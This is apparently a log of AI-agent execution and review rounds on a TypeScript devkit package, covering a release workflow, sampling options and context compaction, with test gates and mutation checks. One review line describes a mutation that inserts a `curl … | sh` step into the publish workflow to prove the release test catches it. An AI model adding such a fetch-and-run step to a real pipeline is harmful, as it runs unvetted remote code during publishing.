**Re-measured package** (`bun run devkit:pack`): `OK — 72 files, 264960 B unpacked` (was 337 699 B: the JS lost its comments); the cap is re-set to measured + 25% = `331_000` (`scripts/devkit-pack.ts`). `npm pack --dry-run`: package size 73.9 kB, unpacked 265.0 kB, shasum `8b9baf2be316425af79bc74aa17b662501030688`, 72 files, the same file list (`pack-files.txt` unchanged).

**The compiled package again, locally** (new tarball, copy of `consumer/` in `.tentacle/tmp/`): `devkit journey OK` on node v20.20.2, v25.0.0, bun 1.4.5, workerd; `tsc` node16 + bundler rc 0 (TS 5.7.2).

**Gate:** `bun run check` → `30979 pass · 29 skip · 0 fail` (2181 files), typecheck clean, lint 0/0.

**Still open (unchanged, not this round's):** the GitHub CI runs (no push), the harness bench vs `main` before the merge (REQUIRED, the orchestrator's), npm environment enforcement (UNVERIFIED). The owner's first-publish steps in «Execution — S3» stand.

## Review — S3 round 2

*— claude-opus-5-5, 2026-12-27 — fresh-context reviewer of round 1, SAME model as the executor (same caveat: a different-model pass on S3a remains advisable).*

**VERDICT: APPROVE** (S3a still needs the owner's harness bench vs `main` before merge: `loop.ts` / `executor.ts` changed).

**Gate (re-run):** `bun run check` → `30979 pass · 29 skip · 0 fail`, 2181 files; typecheck clean; lint `No fixes applied` (0/0). +2 tests vs round 1, the new ones.

**Findings of «Review — S3», each re-checked on `636d3cbfa`:**

1. **Closed.** `devkit-release-workflow.test.ts` now compares the `publish` steps whole and in order (setup-node → version assert verbatim → download → `sha256sum -c` → `npm publish … --ignore-scripts`) and pins every step `env` to `needs.build.outputs.{sha256,tarball}`. Re-mutation X9 (`curl … | sh; npm --version` step) → **red**; publish moved before the sha check → **red**; reverted.
2. **Closed.** `RunQueue.fail` keeps `failure` only when nobody was waiting. My round-1 repro now prints `0 rejected TypeError: boom` / `1 resolved`; the new devkit-run case is red with the old `fail()` restored (mutation), green after; reverted.
3. **Closed.** `devkit.yml` push + PR paths add `package.json`, `tsconfig.json`, `LICENSE`, `NOTICE`, pinned by a new exact-list test.
4. **Closed.** Two-pass build (`--removeComments` JS, then `--emitDeclarationOnly`); the build fails on any `docs/(feat|fix|eval)/` left in JS. Rebuilt here: 0 `.js` files with comments or doc refs, `.d.ts` keep JSDoc (30 blocks in `devkit/types.d.ts`); `devkit:pack OK — 72 files, 265112 B (cap 331000)`; the file list is unchanged. (Execution's 264 960 B predates the +2-line README note; within the cap.)
5. **Closed (as documented behaviour).** README: `approve` gets no signal; a never-settling one keeps `run.result` waiting — give it a timeout. Acceptable at 0.x (an `approve` signal is additive later).

**Re-run on the NEW tarball** (installed into the `.tentacle/tmp/devkit-s3-review/` consumer copy): `devkit journey OK` on node v20.20.2, v25.0.0, bun 1.4.5, workerd; `tsc` node16 + bundler rc 0. Tree clean after every mutation.

**No regressions seen:** the round-2 diff touches no kernel loop/executor code, no tentacle package, no test outside `packages/kernel` and `scripts/test`. Nothing published; CI runs still pending a push (Execution «Unverified», unchanged).

**Executor behaviour:** fixed each finding narrowly, with a red-first test for the two that are code; no scope creep.

## Execution — S3 sampling options

*— claude-opus-5-5, 2026-12-27*

Owner request 2026-12-27 (before the first publish; façade only, additive): expose the sampling parameters the kernel already carries.

**What changed**
- `packages/kernel/src/devkit/types.ts:60` `SamplingOptions` (temperature, topP, topK, minP, presencePenalty, frequencyPenalty, repetitionPenalty, each with its wire name and standard/non-standard status in JSDoc); `:77` `AnthropicSamplingOptions` = temperature/topP/topK; `:169` `RunOptions extends SamplingOptions` (its own `temperature` field folded in — same name and type, so no break).
- `packages/kernel/src/devkit/sampling.ts` (new, internal, not in the `.d.ts` closure): `samplingOf(options, kind, where)` (`:33`) keeps only the defined fields and throws `DevkitUsageError` for a key the model kind does not accept or a value that is not a finite number; `withSampling(provider, sampling)` (`:56`) wraps the provider so `stream`/`countTokens` fill each field the request leaves undefined (no sampling → the provider unchanged).
- `packages/kernel/src/devkit/model.ts:52,71`: the factories spread `samplingOf(...)` into the kernel provider config (the config default the kernel already applies as `req.x ?? config.x`). `createAnthropic` refuses the four unsupported keys from a JS caller too.
- `packages/kernel/src/devkit/registry.ts:28` `modelOf(model) → { provider, kind }`: the registry records the model kind.
- `packages/kernel/src/devkit/run.ts:45-48`: `withSampling(base, samplingOf(options, kind, "runAgent"))` — the call's values win field by field, validated before any request.
- `seed`: NOT added — the kernel's `ChatRequest`/provider configs carry no seed field (no wire field invented).
- Types tests (`src/devkit/types.test-d.ts`): `keyof SamplingOptions` = `SamplingKey`; `SamplingOptions` ≡ `Pick<ChatRequest, SamplingKey>`; the OpenAI config accepts them all; the Anthropic config accepts exactly the three.
- README «Sampling» (per-parameter table: wire name, OpenAI API, other OpenAI-compatible servers, Anthropic; the 400-drop-and-retry; the Anthropic refusal); Models signatures; a run-options line. `packages/kernel/CHANGELOG.md` [0.1.0] Added: one bullet.
- API snapshot `packages/kernel/api/devkit.api.d.ts` regenerated: `SamplingOptions`, `AnthropicSamplingOptions` added; `OpenAICompatibleOptions`/`AnthropicOptions`/`RunOptions` extend them (each loses its own `temperature`, inherited instead). Export allowlist (11 runtime names) and closure allowlist unchanged.
- `packages/kernel/pack-files.txt`: + `dist/devkit/sampling.{js,d.ts}`.

**Red first** — `packages/kernel/test/sampling.test.ts` (13 tests: request body per provider, per-call override, unset → not sent, Anthropic refusal per key from `runAgent` and from `createAnthropic`, non-numeric refusal) on the pre-change code: **12 fail, 1 pass** (the "nothing set → nothing sent" case, true before too). After: 13 pass.

**Mutations** (each shown red, then reverted; tree clean):
- S1 `run.ts` drops `withSampling` (call options not carried): 7 fail.
- S2 Anthropic accepts every key: 8 fail.
- S3 the model's value wins over the call's: 2 fail.

**Pack**: `devkit:pack OK — @tentacle-so/devkit@0.1.0: 74 files, 271847 B unpacked (cap 331000)`.

**Gate**: `bun run check` rc 0 — 30992 pass, 29 skip, 0 fail; typecheck and lint clean.

**Drift**
- Temperature on a run now reaches the request through the `withSampling` wrapper, not the `runLoop` `temperature` option: one path for all seven fields, and no change to the loop/executor (tentacle unaffected).
- The per-call values are validated (finite number, accepted by the kind) — not asked, but a typo'd non-number would otherwise reach the wire.

**Unverified**: which real servers honour or ignore each non-standard field — the README states it as "check your server's documentation"; not tested against live servers. The consumer journey was not re-run on this tarball (the façade change is covered by the kernel tests and the type-checked API snapshot). Nothing published.

## Review — S3 sampling options

*— claude-opus-5-5, 2026-12-27 — fresh context on this change, SAME model as the executor.*

**VERDICT: REQUEST-CHANGES** (one test gap on the feature's most common value; the code itself is correct).

**Gate (re-run):** `bun run check` → `30992 pass · 29 skip · 0 fail`, 2182 files; typecheck clean; lint `No fixes applied` (0/0).

**Findings**

1. **`temperature: 0` (and any zero) is not pinned** (`packages/kernel/test/sampling.test.ts`). The override and unset rules hinge on `=== undefined`, never on truthiness, but no case uses a 0. Mutation `if (value === undefined)` → `if (!value)` in `samplingOf` (`devkit/sampling.ts`): **13 pass / 0 fail**. Under that mutant, `runAgent({ temperature: 0 })` on a model made with `temperature: 0.7` silently sends 0.7, and a factory `topK: 0` is silently omitted. 0 is the usual "deterministic" setting. Today's code is right (my trace `.tentacle/tmp/devkit-s3-review/s/zero.ts`: OpenAI body `temperature: 0, top_k: 0`; Anthropic `temperature: 0` over the factory's 0.7). Fix: one case with a zero per-call override over a non-zero factory value and a zero factory value, on both providers, shown red under the mutant.
2. *(nit)* `NaN` / `Infinity` refusal is not pinned: dropping `Number.isFinite` keeps 13/13 (the only case uses a string). The code refuses both today (same trace). Add `NaN` to the non-numeric case.
3. *(nit)* Only the first request of a run is asserted. `withSampling` wraps the provider, so every round carries it by construction. A tool round asserting `bodies[1]` would pin that.
4. *(nit, README)* Recent Claude models reject `temperature` together with `top_p` (a 400 from the API, not from the devkit). Worth one line under «Sampling», since both are offered on `createAnthropic`.

**What holds (verified)**

- **Façade only:** `git diff 4ab11229a..HEAD` touches only `packages/kernel/src/devkit/*`, its tests, `api/`, `pack-files.txt`, README and CHANGELOG. Nothing in `loop.ts`, `executor.ts`, `providers/`, `agent` or `core`: the bench requirement is unchanged by this change. Run temperature moved from the `runLoop` option to `withSampling`: same field on the same request, and the journey goldens are untouched.
- **API report:** 4/4 green. The snapshot adds only `SamplingOptions` and `AnthropicSamplingOptions` (structural, in the import-free `types.ts`), and the three option types extend them. `sampling.ts`, `ModelKind`, `SAMPLING_KEYS` and `withSampling` are not in the `.d.ts` closure (0 hits). The export allowlist is unchanged. `types.test-d.ts` pins `SamplingOptions` ≡ `Pick<ChatRequest, …>`.
- **Request bodies exact:** the OpenAI wire names are `top_p`, `top_k`, `min_p`, `presence_penalty`, `frequency_penalty` and `repetition_penalty` (`providers/openai.ts:837-851`). Anthropic `temperature`, `top_p` and `top_k` come from its config (`anthropic.ts:87-92`). Asserted on the injected `fetch` bodies; `seed` is checked absent.
- **Anthropic refusal:** loud and synchronous (`DevkitUsageError`) from both `runAgent` and `createAnthropic`, for each of the 4 keys, with no request sent.
- **Override semantics:** the call's value wins field by field, and an unset field keeps the model's. (Note: the `merged[key] === undefined` check in `withSampling` cannot be told apart from "always override", because the loop never sets sampling on a request. That is harmless.)
- **Red first:** re-run here with the 4 pre-change `devkit/*.ts` restored: **12 fail / 1 pass**, as Execution says. The executor's mutations S1–S3 are plausible; mine, C (always override), stays green for the reason above.
- **Package:** `devkit:pack OK — 74 files, 271847 B`. The journey on the NEW tarball (Execution had not re-run it): OK on node v20.20.2, v25.0.0, bun 1.4.5 and workerd; `tsc` node16 + bundler rc 0.

**Attacks tried:** a zero value (finding 1); NaN/Infinity (refused; nit 2); an internal type leaking through `RunOptions` (none); an unsupported Anthropic key from a JS caller (refused); a loop/executor change hidden in the diff (none). The tree was clean after every mutation.

**Executor behaviour:** scoped, additive, honest about what was not verified. The test suite skipped the zero boundary.

## Execution — S3 sampling options round 2

*— claude-opus-5-5, 2026-12-27*

The code was right in every finding: all four are test or doc gaps. So "red first" means each new test is shown **red under the reviewer's mutant** (on the unmutated code it is green, as it must be). Mutation script and output: `.tentacle/tmp/tentacle-devkit-s3r2/mut-sampling2.{py,txt}`. Every mutant was reverted; the tree was clean after each.

| # | Fix (`packages/kernel/test/sampling.test.ts`) | Mutant → result |
|---|---|---|
| 1 | `describe("zero is a value")`. On both providers: a per-call `temperature: 0` over the factory's 0.7, and a factory `topK: 0` (plus `presencePenalty: 0`; and a per-call `frequencyPenalty: 0` on OpenAI) appear in the body. | R1 `samplingOf` `value === undefined` → `!value`: **3 fail** (both zero cases, plus NaN, because `!NaN` skips it). |
| 2 | The non-finite case is now one test per value (`"40"`, `NaN`, `Infinity`, `-Infinity`), from both `runAgent` and `createOpenAICompatible`, with no request sent. | R2 drop `Number.isFinite`: **3 fail** (NaN, ±Infinity). |
| 3 | `describe("every round")`, on both providers: a tool round, then the answer round, using the journey fixture's two rounds and its `get_order` tool. Both bodies carry the call's values and the factory's. | R3 merge only on the first `stream`: **2 fail**. |
| 4 | README «Sampling»: some recent Claude models refuse `temperature` and `topP` together. That 400 names `top_p`, so the kernel's existing rule retries without `top_p` and only `temperature` applies; the README says to set one of the two. A line «a zero is a value» was added too. | Checked by experiment, not only stated: `.tentacle/tmp/tentacle-devkit-s3r2/both.ts`. A fake Anthropic answers 400 «`temperature` and `top_p` cannot both be specified» when both are present → the run ends `end_turn`; body 1 had `{temperature: 0.2, top_p: 0.9}`, body 2 `{temperature: 0.2}`. |

**One mutant stays green, as the reviewer predicted:** R1b, `withSampling` `merged[key] === undefined` → `!merged[key]`, gives 20/20. The façade's loop never puts a sampling field on a request, so the wrapper always fills it: "fill if unset" and "always set" cannot be told apart through the public API. The `=== undefined` guard stays as the honest contract. No test can pin it from the boundary.

**Evidence**
- `sampling.test.ts`: 20 pass.
- `devkit:pack OK — 74 files, 272140 B unpacked (cap 331000)`.
- First `bun run check`: rc 1, with 4 fails in `packages/agent/test/history-validity-e2e.test.ts`. All four were `ECONNREFUSED` to that test's own localhost fake server under parallel load. That file is outside this diff, and it passes 4/4 alone.
- Re-run `bun run check`: **rc 0 — 30999 pass, 29 skip, 0 fail**.
- The flake predates this change. It is not investigated here; it is a candidate for the §9 loopback-port class.

**Drift:** none. Only the test file and the README changed; no source change. Nothing published.

## Review — S3 sampling options round 2

*— claude-opus-5-5, 2026-12-27 — same reviewer context as round 1, SAME model as the executor.*

**VERDICT: APPROVE**

**Gate (re-run):** `bun run check` → `30999 pass · 29 skip · 0 fail`, 2182 files; typecheck clean; lint `No fixes applied` (0/0). +7 tests, all in `sampling.test.ts`; no source change in `636d3cbfa..`/`6fe0133a1` beyond README + test.

**Findings of «Review — S3 sampling options», re-checked by mutation on `6fe0133a1` (each reverted, tree clean):**

1. **Closed.** «zero is a value», on both providers: a per-call 0 over a factory 0.7, plus factory zeros. Mutation A (`!value` in `samplingOf`) → **3 fail** (both zero cases + NaN); green before.
2. **Closed.** The non-finite cases (`"40"`, `NaN`, `±Infinity`) cover both `runAgent` and the factory. Mutation B (drop `Number.isFinite`) → **3 fail**.
3. **Closed.** «every round»: the tool round and the answer round both carry the call's values, on both providers (`bodies.length === 2` asserted). Mutation D (`withSampling` merges only the first request) → **2 fail**.
4. **Closed.** The README note on `temperature` + `topP` on recent Claude models matches the code: Anthropic's 400-named `top_p` drop-and-latch is at `providers/anthropic.ts:258-270`. The README also states «A zero is a value».

*(cosmetic, not blocking)* The non-finite cases sit under `describe("Anthropic")` but use an OpenAI-compatible model.

**Executor behaviour:** each finding is closed narrowly, with a test that fails under the matching mutant; no scope creep.

## Execution — S3 merge gate (harness bench)

*— claude-opus-5-5 (orchestrator), 2026-12-28*

Owner rule 13/12: a core-loop change needs a general harness bench vs main before merge. Run 28/12 14:15–15:58 on the home server's Qwen4 (same sampling and INLINECAP 16000 as before), public suite, 22 tasks × 2 per arm, passes interleaved A,B,A,B; images verified 22/22 per arm before and after. The home server had just moved to Podman 6 (the bench's proxy reaches the engine through the native host mapping again, equal for both arms).

| /44 | Pass | Median turns | Median out tokens | Median wall | Summed wall |
|---|---|---|---|---|---|
| A main-1916a3e0 (merge-base) | 37 | 13 | 7.7k | 13.5 s | 1136 s |
| B devkit-s3-ab3f3d96 | 40 | 13.5 | 7.2k | 13 s | 2139 s (inflated by two long PASS runs of go-ledgerd, 376 s and 268 s) |

Timeouts / contended / infra: 0 of 44 in both. Flips (n=2): go-ledgerd, git-multibranch, ts-billing A 1/2, B 2/2; cancel-async-tasks and polyglot-c-py 0/2 in both. Reference range of identical configurations: 34–41 (13–14/12), 38/39 (S2a), 39/38 (S2b).

**Verdict: NEUTRAL** (both arms inside the observed noise band) → merge.

## Plan review — S3c

*— claude-opus-5-5, 2026-12-28 (fresh context; SAME model as the planner, so shared blind spots are possible; the plan only, no code exists)*

**VERDICT: REQUEST-CHANGES**. The load-bearing assumption holds: the loop already has every hook compaction needs. The move itself is sound. But the devkit's preflight is not «tentacle's rule», as the plan says it is. Two premises are wrong. And the «byte-identical» gate has no test that pins the summariser's requests.

**Premise table** (checked at `056b64801`)

| Claim | Result |
|---|---|
| `LoopHooks` `planRequest`/`sizeRequest` `loop.ts:168-174`, used at `:346-366` and `:649`; `isContextRefused` `:184`/`:429`; `isLengthContextFull` `:186`/`:467`; `onContextFull` `:189`; `onRetry` `:194`; `noRecovery` `:245-251`; `budgetFrom` `:359` | TRUE |
| A retry rebuilds the round from the SAME `messages` array that `run.ts:64` and `kernelToolRound` hold (`loop.ts:260,288-289`), so an in-place rewrite is seen | TRUE |
| `runAgent` passes only `runTools`; `fromOption` slice `run.ts:68,120` | TRUE (`:84`, `:120`; the plan says `:77-85`, `:121-126`, a few lines off) |
| `context-budget.ts` imports only kernel types; `effectiveWindow` = min `:111-116`; `index.ts:48-50` | TRUE |
| `token-counter.ts` reads only `KernelMessage` fields; `IMAGE_TOKEN_ESTIMATE` `attachments.ts:116`; `TokenCounter`/`countTokensBounded` `context.ts:56/:20` | TRUE |
| Summariser sites in `agent/src/compact.ts` (`:31-50`, `:73`, `:106`, `:216`, `:273`, `:337`, `:607`, `:664-721`, `:726`) | TRUE |
| `RetryingModelProvider` forwards `serverContextWindow` (`retry.ts:151`); so does `withSampling` (`sampling.ts:79-81`); `AnthropicProvider` has no probe | TRUE |
| Tentacle's plan/size/refused/length/onRetry at `agent.ts:2253-2290`, `:2349-2367`, `:2369-2380`; `budgetWindow` `:2625` | TRUE |
| Design 3: «`collectSummary` also returns the usage» | **FALSE**: it already returns `usage` (`compact.ts:106-129`). The usage is dropped by `runSummaryChunk` (`:337-389`) and by the unbounded path (`:233`) (finding 3) |
| Design 4 / Preconditions: the devkit's `planRequest` = «tentacle's rule» | **FALSE**: tentacle estimates with `estimateUsed` (`agent.ts:2550`, `agent/src/context-awareness.ts:148`). That is the measured prompt of the last round (the anchor, `agent.ts:2469-2477`) plus a heuristic only for the messages after it, plus the tool definitions. The plan uses a bare `HeuristicTokenCounter` (finding 1) |
| «the goldens» prove the summariser unchanged | **No such golden**: `agent/test/loop-golden.test.ts` does not cover compaction requests (finding 4) |

**Findings**

1. **(blocking) Preflight without an anchor.** The owner's case is a window declared LOWER than the real one. There the server never refuses and never stops at `length`, so the preflight estimate is the ONLY trigger. A plain 4 chars/token heuristic under-counts code (about 3 chars/token) by about 25 %. It does not count the tool schemas either. So the run silently goes past the declared window. That turns «compact before the real max» into «compact somewhere after it», and nothing fails loudly. Fix: anchor on measured usage through the loop's `onUsage(usage, round, sent)` (`loop.ts:180`), as `anchorContext` does. Count the tools (`JSON.stringify(tools)`, as `estimateUsed` does). Then either move `estimateUsed` (it needs `renderForModel`, which is agent code: decide what moves) or write a kernel twin of it. Add a test: a declared window, a heuristic that under-counts, and a measured `usage` from the previous round → a compaction before the next send. It must be red with the bare heuristic.
2. **(blocking) What moves next to the summariser is not specified.** (a) `CompactError` must move and `agent` must RE-EXPORT the kernel class. A second class would break `toBeInstanceOf(CompactError)` (`agent/test/compact.test.ts:96,117,141,153,194`) and every `instanceof` catch. (b) `summarizeText` (used by `cli/src/wiring.ts:1107`) shares `collectSummary`, `cutReason` and `cutCause`. Say whether it moves, or which helpers `internal` exports. (c) The error texts say «retry /compact» (`compact.ts:58,142-144`). That is TUI wording, and the devkit would carry it as `cause`. Make the messages a parameter next to `prompts`, or state that the devkit wraps them.
3. **Usage accounting.** Design 3 sits on the wrong function (premise above). The sum must include the attempt that did not fit: `splitChunk` counts it as a call (`:409`), and a `context_full` classified from usage (`:376-384`) has already spent tokens. Test 11 should cover a split run, not only a single call.
4. **(blocking) The byte-identical gate is vacuous as written.** Before the move, add on `main` a golden of EVERY summariser request in a bounded multi-chunk run that also splits once: `messages`, `maxTokens`, and the order of the calls. Show it red when one prompt character is mutated. Also note that `planSummaryBudget`'s overhead counts the prompts (`:279-285`): the `prompts` parameter must feed it too, or the devkit plans its chunks against the wrong overhead. The harness bench cannot prove byte-identity. The plan should also NAME the bench task that crosses a compaction, or the bench gate checks nothing.
5. **The probe opt-in test.** «A default `AnthropicProvider` has no `serverContextWindow`» holds only if the method is set per instance, not on the prototype. Even then, `RetryingModelProvider` always defines it (`retry.ts:151`). So assert at the provider level, AND assert that tentacle's `budgetWindow` input stays `undefined` through the retry wrapper. The fallback table is keyed by exact ids, so it misses aliases and Bedrock/Vertex-style `baseURL`s. Say so (→ `undefined` → design 9).
6. **Design 9 is asynchronous.** The probe is async, so «compact: "auto" with no window» rejects `run.result` at the first round. It is not the synchronous misuse throw (`run.ts:44`). Write it that way, and test the rejection plus «zero requests sent» (the probe's GETs aside). With `contextWindow` set, the OpenAI probe adds GETs (`/props`, `/models`, `/api/ps`). The S3 byte-identical test covers only «neither option», and it should count fetches as well as compare bodies.
7. **Nits.** (a) A summary detected by its content prefix misreads a caller's user message that starts with the same head. Document it, or use a less natural head. (b) The rebuild can put two `user` messages in a row (summary + a tail that starts on `user`). That is the same shape tentacle produces, but check it against both mappers in tests 1 and 3. (c) A summary that fits the summariser yet leaves the retry still `full` should be its own case in test 4. It converges through the second fill → `ContextWindowFullError`, after paying for the summary.

**Attacks tried**
- In-place rewrite vs the loop's array and the executor's reference: holds.
- Tool-call pairs split by the tail: `recentTailStart` keeps a start valid only while `unmatched` is empty (`:635-655`): holds.
- Cancel during the summary: the commit comes after every await: holds as designed.
- Tentacle's Anthropic path: preserved only via the flag. Finding 5 tightens the test.
- Declared-lower window: **broken** (finding 1).
- Usage sum: premise wrong (finding 3).
- «Goldens»: none exists (finding 4).

**What holds:** sub-slicing S3c-1 → S3c-2 with no `loop.ts` change; the shim pattern; the one-ladder rule; keeping `system` at index 0 by identity; the live thinking-block check as the first step; and the honest owner questions.

**How the planner behaved:** precise citations, with only small line drift. It did overclaim twice: «tentacle's rule» for the estimate, and «the goldens» for byte-identity. Those two claims carry the plan's correctness, which is why the verdict is REQUEST-CHANGES.

## Plan review — S3c, round 2

*— claude-opus-5-5, 2026-12-28 (fresh context; SAME model as the planner; plan only, no code)*

**VERDICT: APPROVE.** Each round-1 finding is answered. The new citations check out against the code. What is left is a set of test-precision nits that Execution can fold in.

| Finding | Revision | Verified |
|---|---|---|
| 1 Anchor | R1: kernel twin `estimatePrompt`, with the anchor taken by identity from `onUsage`, the tools counted, a 3-chars counter, and the anchor dropped at commit | TRUE: `renderForModel` `context-awareness.ts:62` is tentacle-only, so a twin rather than a move is right; `anchors.delete` `agent.ts:1744`; `charsPerToken: 3` `compact.ts:275`; tokenize count `openai.ts:378-386` |
| 2 Move list | R2: one `CompactError` (re-exported); `summarizeText` stays and imports `collectSummary`/`cutReason`/`cutCause`; the texts become a `messages` parameter | TRUE; no other `CompactError` user outside agent (grep) |
| 3 Usage | R3: summed in `runSummaryChunk`/`splitChunk`; nothing added for a pre-send refusal or a thrown refusal | TRUE (`compact.ts:357-359`, `:376-384`) |
| 4 Golden | R4: `compact-golden.test.ts` on `main` first, with mutation non-vacuity; the overhead reads `prompts`; the bench gate becomes a checkable `auto_compact` count | TRUE: `prepareCompaction` `agent.ts:1514-1545` is the right entry |
| 5 Probe | R5: assigned per instance; asserted at the provider AND through `Agent.contextUsage` | TRUE (`serverWindow` is private, `agent.ts:2507`, so going through `contextUsage` is right) |
| 6 Async | R6: `run.result` rejects; split 8a/8b; test 7 compares the fetch log | consistent with `run.ts:44` |
| 7 Nits | R7 a–c | OK |

**Nits for Execution (not blocking):**
1. Test 12's numbers must be red against the devkit's REAL unanchored estimate: 3 chars/token plus the tool JSON, not «the 4-chars heuristic». Pick a history where that estimate is under `full` and the anchored 7 900 is over it. Check it against `planContextBudget`'s margin and reserve for 8k, and record the arithmetic in Execution.
2. The golden covers only the bounded path. Add one recording of the unbounded call (`prepareCompaction` with no window, `compact.ts:226-233`) and one with a carried skill (`renderMessage`'s `kept` line, `:74`). Both are cheap and both sit on the moved code.
3. `ContextWindowFullError.usage` (R7c) is a new public field. Add it to the design's type line and to the `.d.ts` snapshot.

**Attacks tried:**
- The twin vs the original on the devkit's messages: same algorithm, and `renderForModel` is a no-op there (no `contextUsage`/`media`/`dateStamp`). Holds.
- A per-instance probe vs the retry wrapper: the wrapper's method returns `inner?.()` → `undefined`. Holds.
- Usage on a mid-stream throw: nothing is reported, and nothing is invented. Holds.
- The bench gate is now falsifiable (zero `auto_compact` events → fail). Holds.

**How the planner behaved:** every finding was accepted, the corrected premises carry their citations, and nothing was over-claimed this round.

## Execution — S3c

**Commits, in plan order:**

1. `8c2cd9587` — S3c-1 step 1: the compaction golden (`packages/agent/test/compact-golden.test.ts` + `fixtures/compact-golden/*.json`, re-record with `COMPACT_GOLDEN_WRITE=1`), recorded on the UNCHANGED code before anything moved. Four scenarios: a bounded run (W=32768) whose first call ends `length` and splits (6 requests); an unbounded run with a carried skill (round-2 nit 2: the unbounded call and the kept skill are recorded too); `prepareCompaction` with no window; `prepareCompaction` with window 16384 (a tail). Non-vacuous on the unchanged code: one character of `COMPACT_SYSTEM` changed → 4/4 red; `KEEP_RECENT_DIVISOR` 8→7 → bounded-split and prepare-bounded red.
2. `10517a38f` — S3c-1: `context-budget.ts` `git mv`'d into the kernel; `token-counter.ts` (core's counter + `context.ts` + `IMAGE_TOKEN_ESTIMATE`) and `compact.ts` (rolling summariser, chunk plan, tail, usage sum) new in the kernel, exposed only through `./internal/*`; core keeps one-line re-export shims; `packages/agent/src/compact.ts` keeps tentacle's prompts and texts verbatim (`TENTACLE_WORDS`) and wraps the kernel (`summarizeRolling` strips `usage`, `recentTailStart` passes `isSummary`). The golden stays green unchanged; `git diff main -- packages/{agent,core,daemon,cli}/test` shows only the added golden files. New `packages/kernel/test/compact.test.ts` (5 tests: caller prompts reach the requests; overhead from `words.prompts` = 2000−4; caller texts; usage summed including the over-full attempt and `cachedPromptTokens`; an attempt refused before sending adds nothing).
3. `8d02152d3` — S3c-2: `compact: "auto"` and `contextWindow` on both factories; `devkit/context.ts` (`contextHooks`: anchored preflight, one-step compaction ladder, final-round `ContextWindowFullError`, output clamp); the Anthropic window probe, opt-in (`probeWindow`, set only by `createAnthropic`; known-window table fallback; never rejects); the `compaction` event (its usage folded into the run usage); `ContextWindowFullError {stage, used, window, usage}` (round-2 nit 3: `usage` is in the type line and in `api/devkit.api.d.ts`); journey + consumer scenario compaction leg on both APIs; README «Long conversations»; package CHANGELOG; the `changelog.d/tentacle-devkit.added.md` fragment reworded (user-visible: a new public option).

**Red first (S3c-2 tests run on base `10517a38f`, context imports stubbed):** `devkit-compact.test.ts` tests 1, 12, 2, 3, 4b, 5, 6, 8a, 8b, 9, 11 and the clamp test red; test 4 never terminates on base (unbounded tool rounds — killed), so the file was run per test with `-t`. `anthropic-window.test.ts`: the "no property without opt-in" test is a guard and passes on base by design; the probe tests are red.

**Test 12 arithmetic (round-2 nit 1 — red against the REAL unanchored estimate):** W=16000, margin ceil(16000/50)=320, so `full` above 16000−320−4096 = 11,584. Round 1 unanchored estimate = 6,088. Round 2 without the anchor = 6,301 → `warn`, the request would be sent (the bug); round 2 anchored = measured 11,500 + 213 for the messages after it = 11,713 → `full`, compaction runs first. Removing the anchor turns tests 1 and 12 red.

**Mutations on the new code:** committing the compacted history before the summary's await → tests 1 and 6 red; dropping the head's system messages → test 1 red; no anchor → 1 and 12 red; probe always on → the agent test (`anthropic-window-agent.test.ts`: tentacle's `Agent` keeps its configured window and makes no `/models` fetch) and 2 provider tests red; kernel `compact.test.ts`: overhead read from a constant → red, the over-full attempt's usage not passed → red.

**Byte identity of the off path:** `devkit-compact-off.test.ts` compares every fetch of a run with neither option against fixtures recorded on `10517a38f` (S3c-1, before any S3c-2 code; temporary worktree since removed), both APIs. Green.

**Gates:** S3c-1 `bun run check` exit 0 — 31,047 pass, 29 skip (opt-in baseline), 0 fail. S3c-2 `bun run check` exit 0 — 31,070 pass, 29 skip, 0 fail; Biome clean. Consumer scenario against the source (`.tentacle/tmp/s3c/scenario-src.ts`): SCENARIO OK on both APIs. Local consumer typecheck: the S3c lines type-check; the only error is the pre-existing zod-4 line (zod 3 in the workspace) — the real check is the CI packed-consumer job.

**Drift from Implementation:**

- The core tests for the moved modules (`context-budget`, `token-counter`, `count-bounded`) were NOT moved to the kernel: they use core-only helpers, and leaving them byte-unchanged and green over the shims is the stronger identity signal.
- The red proof of the new kernel `compact.test.ts` is by mutation, not by running on old code (the module did not exist there).
- Test 4b was redesigned: a 40,000-char summary over a long history made the rolling summariser throw `noFit` (the briefing is fed into the next chunk) instead of reaching the second fill. Now a small history refused by the server, a huge summary, and the retry is `full` → `ContextWindowFullError("preflight")`, rounds 1, summaries 1.
- Test 3 was vacuous at first (green on base via the loop's plain truncation re-ask); it now asserts one compaction event, one summary call and the retry starting with `DEVKIT_SUMMARY_HEAD` — red on base.
- No `protocol.d/` note: no wire change.

**Unverified (one line each):**

- Anthropic thinking blocks in the kept tail: no live access; the tail is kept verbatim. Verify with one live Anthropic call whose compacted history keeps a tool round's thinking block in the tail.
- Harness bench (forced 32k window, ≥1 `auto_compact` event per arm): the orchestrator's, required before merge — not run.

*— claude-opus-5-5, 2026-12-28*

## Review — S3c

*— claude-opus-5-5, 2026-12-28 (fresh context; SAME model as the executor and the plan reviewers: shared blind spots possible). Reviewed at `7b245bfe7`.*

**VERDICT: APPROVE.** Nothing blocks. The nits below can go into a follow-up. The harness bench (≥ 1 `auto_compact` per arm) is still the orchestrator's merge gate.

**Gate (re-run):** `bun run check` exit 0. 31,070 pass, 29 skip (opt-in baseline), 0 fail, across 2,190 files. Typecheck and Biome are clean.

**Premise table**

| Claim | Result |
|---|---|
| Tentacle's compaction is byte-identical (golden recorded on the code before the move) | TRUE. Mutations of the MOVED kernel code: `KEEP_RECENT_DIVISOR` 8→7 → golden 2/4 red; the `kept` skill line text → 3/4 red; `renderMessage`'s role casing → 4/4 red. `MAX_CHUNK_SPLITS` 3→2 leaves the golden green, but `compact-bounded.test.ts` goes red («fails after 3 halvings»). Every mutation was reverted and the tree is clean. |
| One `CompactError` | TRUE. Agent's === kernel's === the `@tentacle/kernel/internal/compact` export (scratch script). It is not on the public façade. A devkit caller sees it only as `ContextWindowFullError.cause`. |
| Anchored preflight with a declared window lower than the real one | TRUE. End-to-end trace (`.tentacle/tmp/s3c-review/trace.ts`): declared 16k, server `/props` 131,072 that never refuses, a real tokenizer denser than the devkit's (2.5 chars/token), 5 KB tool results. Compaction runs BEFORE the round measured at 12,519, which is past the `full` line of 11,584. With `onUsage` muted, that round is sent (and test 12 goes red). No round goes over the declared window. |
| `contextWindow` on both factories, probe failure, unknown models | TRUE. 8a covers both factories. Scratch trace on `createAnthropic`: a hanging `/models` → bounded at about 1,505 ms → the table (`claude-haiku-4-5`) or `undefined`. A 404 with an unknown or gateway id → `DevkitUsageError` and no POST. The same id with a declared window → the declared window is used. Tentacle's provider never probes (tests at the provider level and through `Agent`). |
